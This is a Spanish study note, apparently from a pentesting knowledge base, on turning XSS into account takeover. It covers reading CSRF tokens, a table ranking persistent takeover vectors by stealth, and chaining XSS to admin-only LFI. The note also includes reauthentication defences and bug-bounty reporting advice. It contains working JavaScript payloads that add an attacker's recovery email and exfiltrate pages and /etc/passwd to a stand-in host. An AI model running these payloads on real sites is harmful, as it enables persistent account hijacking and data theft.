---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "Account takeover desde un XSS: por qué el token CSRF no protege, qué vector sobrevive al cambio de contraseña y cómo encadenar con bugs inalcanzables"
Fecha de actualización: 2026-12-11
Nota previa: "[[00 - Introducción a la explotación XSS avanzada]]"
Nota siguiente: "[[02 - Enumeración de APIs internas]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
Con control sobre la sesión de la víctima, el XSS puede disparar **cualquier** funcionalidad de la aplicación en su nombre. La pregunta no es si se puede, es **qué conviene disparar**: hay una jerarquía clara entre acciones que la víctima revierte en treinta segundos y acciones que te dan acceso permanente.

# Por qué el token CSRF no te frena

Casi todo formulario sensible lleva un token anti-CSRF, y es la primera objeción que recibe un informe de XSS. No aplica: <mark style="background: #ADCCFFA6;">el token CSRF protege contra peticiones **de otro origen**, y tu payload ejecuta en el mismo origen</mark>. Puedes leerlo igual que lo lee el JavaScript legítimo.

Las tres formas en que una aplicación entrega el token, y cómo se obtiene cada una:

```javascript
// 1) Campo oculto en el HTML: pedir la página y parsearla
const doc = new DOMParser().parseFromString(
  await (await fetch('/profile', {credentials:'include'})).text(), 'text/html');
const token = doc.querySelector('[name=csrf_token]').value;

// 2) Meta tag (patrón de Laravel, Rails)
const token2 = document.querySelector('meta[name=csrf-token]').content;

// 3) Double-submit cookie: la cookie NO es HttpOnly por diseño, porque el JS tiene que leerla
const token3 = document.cookie.match(/XSRF-TOKEN=([^;]+)/)[1];
```

<mark style="background: #FF5582A6;">El patrón *double-submit cookie* es el más cómodo para el atacante</mark>: la cookie del token tiene que ser legible por JavaScript para que el front la copie a la cabecera, así que por diseño nunca es `HttpOnly`. Con un XSS, el esquema no aporta nada.

> [!important]+ El argumento para el informe
> Si el programa intenta rebajar la severidad con *"el endpoint está protegido con CSRF"*, la respuesta es una PoC que lee el token y ejecuta la acción. <mark style="background: #8000E1A6;">Es el mismo principio que en [[04 - Bypass de tokens CSRF vía CORS]], pero sin necesitar ningún fallo de CORS: el XSS ya está dentro</mark>.

# Account takeover: la jerarquía por durabilidad

El vector clásico es cambiar la contraseña, y es el **peor** de la lista. La víctima pierde el acceso, lo nota en minutos, llama a soporte y tu acceso dura lo que tarde el reset. Los vectores ordenados por lo que sobreviven:

| **Vector**                                             | **Sobrevive al cambio de contraseña** | **Sobrevive al cierre de sesión global** | **Detectabilidad por la víctima**                                                |
| -------------------------------------------------- | --------------------------------- | ------------------------------------ | ---------------------------------------------------------------------------- |
| Cambiar la contraseña                              | —                                 | —                                    | <mark style="background: #FF5582A6;">Inmediata</mark>                        |
| Robar la cookie de sesión                          | Casi nunca                        | No                                   | Baja                                                                         |
| Añadir **email/teléfono de recuperación**          | **Sí**                            | **Sí**                               | Baja (nadie revisa esa pantalla)                                             |
| Generar una **API key / PAT**                      | **Sí**                            | **Sí**                               | Muy baja                                                                     |
| Registrar una **clave SSH / deploy key**           | **Sí**                            | **Sí**                               | Muy baja                                                                     |
| Registrar un **autenticador MFA** propio           | **Sí**                            | **Sí**                               | Media                                                                        |
| Invitar a un usuario propio con rol alto           | **Sí**                            | **Sí**                               | Media                                                                        |
| Configurar un **webhook** hacia tu infraestructura | **Sí**                            | **Sí**                               | <mark style="background: #FFB8EBA6;">Muy baja, y exfiltra en continuo</mark> |

<mark style="background: #FFB86CA6;">Los cinco de abajo son los que convierten un XSS en acceso persistente</mark>: siguen funcionando después de que la víctima cambie la contraseña, que es el primer gesto de cualquier respuesta a incidentes. Un `Personal Access Token` de un SaaS es, en la práctica, una cuenta paralela que nadie audita.

Y el que más gente olvida: **el email de recuperación**. No te da acceso hoy; te da la capacidad de recuperar la cuenta mañana, pasado y el mes que viene.

```javascript
// El payload completo: leer token, añadir email de recuperación, confirmar
const page = await (await fetch('/settings/security', {credentials:'include'})).text();
const t = new DOMParser().parseFromString(page,'text/html')
            .querySelector('[name=csrf_token]').value;

await fetch('/settings/security', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type':'application/x-www-form-urlencoded'},
  body: new URLSearchParams({recovery_email:'x@x.yz', csrf_token:t})
});

// Confirmar que surtió efecto: exfiltrar la página después
await fetch('https://x.yz/log', {method:'POST',
  body: await (await fetch('/settings/security',{credentials:'include'})).text()});
```

<mark style="background: #ADCCFFA6;">Exfiltrar la página **después** de la acción es el paso que casi nadie da y el que convierte la PoC en prueba</mark>: sin él no sabes si el cambio se aplicó, si pidió confirmación por email o si falló en silencio.

> [!warning]+ La defensa real: reautenticación en operaciones sensibles
> Lo que corta esta familia completa no es el token CSRF, es <mark style="background: #FF5582A6;">pedir la contraseña actual (o un segundo factor) para cambiar la contraseña, el email, el MFA y para generar tokens</mark>. Con reautenticación, el XSS puede leer datos pero no tomar la cuenta — y la severidad del hallazgo baja de verdad. Cuando audites, comprueba **cada** operación sensible por separado: es habitual que el cambio de contraseña pida la actual y el cambio de email no, que es la puerta de atrás al mismo resultado vía reset.

# Encadenar: hacer explotable lo inalcanzable

El XSS no solo dispara funcionalidad existente: es una plataforma para **descubrir y explotar otras vulnerabilidades** en endpoints que solo la víctima alcanza. La metodología:

1. Exfiltrar una página privilegiada desde el contexto de la víctima (`/home` → revela `/admin.php`).
2. Analizar su HTML buscando parámetros interesantes: rutas de fichero, IDs, URLs, plantillas.
3. Probar la vulnerabilidad a través del payload, exfiltrando cada respuesta.

En el caso típico, el panel admin acepta `?view=<fichero>` para cargar vistas — un `Local File Inclusion` de libro:

```javascript
const r = await fetch('/admin.php?view=../../../../etc/passwd', {credentials:'include'});
await fetch('https://x.yz/log', {method:'POST', body: await r.text()});
```

> [!important]+ Por qué esto multiplica el impacto (y el pago)
> Un LFI o un SQLi en un panel accesible solo como administrador se triará como riesgo bajo: *"requiere privilegios de admin"*. <mark style="background: #FFB86CA6;">Un XSS que un administrador dispare elimina ese requisito y convierte el fallo inalcanzable en explotable por cualquiera</mark>. Al reportar, la cadena vale mucho más que las partes: no mandes dos informes de `medium`, manda uno que demuestre `XSS → panel admin → LFI → credenciales de base de datos` con las respuestas exfiltradas como evidencia. Es literalmente el trabajo de [[09 - Defacing|argumentar la severidad]].

La superficie que conviene barrer en el panel privilegiado, por rentabilidad:

| **Qué buscar**                    | **Parámetro típico**                   | **A dónde lleva**                                                             |
| ----------------------------- | ---------------------------------- | ------------------------------------------------------------------------- |
| Inclusión de ficheros         | `?view=`, `?page=`, `?template=`   | [[00 - Introducción a File Inclusion\|LFI]] → código fuente, credenciales |
| Lectura/escritura de ficheros | `?file=`, `?path=`, `?download=`   | Path traversal, a veces escritura → RCE                                   |
| Peticiones salientes          | `?url=`, `?callback=`, `?webhook=` | [[01 - Introducción a SSRF\|SSRF]] → metadatos cloud                      |
| Exportación / informes        | `?format=`, `?export=`             | Inyección en plantilla, CSV injection                                     |
| Ejecución de tareas           | `?cmd=`, `?action=`, `?host=`      | [[00 - Introducción a Command Injection\|Command injection]]              |

Cuando el endpoint objetivo no está en la misma aplicación sino en una **API interna** de la red de la víctima, aparece la barrera de la [[02 - Same-Origin Policy y CORS|Same-Origin Policy]]: [[02 - Enumeración de APIs internas]].

> [!info]+ Fuentes de referencia
> - [PortSwigger — Exploiting XSS to perform actions / steal data](https://portswigger.net/web-security/cross-site-scripting/exploiting)
> - [OWASP ASVS — V4 Access Control y V2 Authentication](https://owasp.org/www-project-application-security-verification-standard/) — los requisitos de reautenticación en operaciones sensibles.
